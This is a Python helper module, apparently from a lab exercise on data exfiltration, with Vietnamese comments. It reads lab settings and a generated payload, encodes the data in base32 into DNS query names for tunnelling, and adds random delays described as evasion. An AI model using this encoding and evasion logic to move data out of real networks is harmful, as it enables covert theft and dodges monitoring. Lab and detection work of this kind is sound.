#!/usr/bin/env python3
"""Thu vien dung chung cho cac client exfil (chay tren Victim).

Cung cap: doc lab.env, duong dan du lieu, chia doan, ma hoa base32 cho DNS,
jitter cho bien the evasion. Chi dung thu vien chuan cua Python.
"""
import base64
import os
import random
import time

HERE = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))
DATA_DIR = os.path.join(REPO_ROOT, "exfil", "data")
PAYLOAD = os.path.join(DATA_DIR, "payload.bin")
MANIFEST = os.path.join(DATA_DIR, "manifest.sha256")


def load_env(path=None):
    """Doc lab.env (KEY=VALUE) thanh dict; lab.local.env ghi de neu co."""
    env = {}
    files = [path or os.path.join(REPO_ROOT, "lab", "lab.env"),
             os.path.join(REPO_ROOT, "lab", "lab.local.env")]
    for fp in files:
        if not os.path.isfile(fp):
            continue
        with open(fp) as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, _, val = line.partition("=")
                key = key.strip()
                val = val.split("#", 1)[0].strip().strip('"').strip("'")
                if key:
                    env[key] = val
    # bien moi truong cung ten se ghi de (vd EXFIL_SESSION)
    env.update({k: v for k, v in os.environ.items() if k in env})
    return env


def read_payload():
    if not os.path.isfile(PAYLOAD):
        raise SystemExit(f"Chua co {PAYLOAD}. Chay: python3 exfil/common/datagen.py")
    with open(PAYLOAD, "rb") as fh:
        return fh.read()


def chunks(data: bytes, size: int):
    for i in range(0, len(data), size):
        yield data[i:i + size]


def b32(data: bytes) -> str:
    """Base32 thuong, bo '=' - an toan cho nhan DNS."""
    return base64.b32encode(data).decode().lower().rstrip("=")


def dns_qnames(data: bytes, session: str, zone: str, label_len: int = 50):
    """Sinh cac ten truy van <seq>.<chunk>.<session>.<zone> tu payload.

    Payload -> base32 -> cat thanh doan <= label_len ky tu (nhan DNS <= 63).
    Khop voi lab/external/dns/reconstruct_dns.py.
    """
    encoded = b32(data)
    seq = 0
    for i in range(0, len(encoded), label_len):
        piece = encoded[i:i + label_len]
        yield seq, f"{seq:04d}.{piece}.{session}.{zone}"
        seq += 1


def jitter(variant: str, base: float = 0.0):
    """Nghi giua cac don vi truyen. baseline = lien tuc; evasion = tre ngau nhien."""
    if variant == "evasion":
        time.sleep(base + random.uniform(0.2, 1.5))
    elif base:
        time.sleep(base)


def new_session(channel: str) -> str:
    return os.environ.get("EXFIL_SESSION") or f"{channel}{time.strftime('%H%M%S')}"
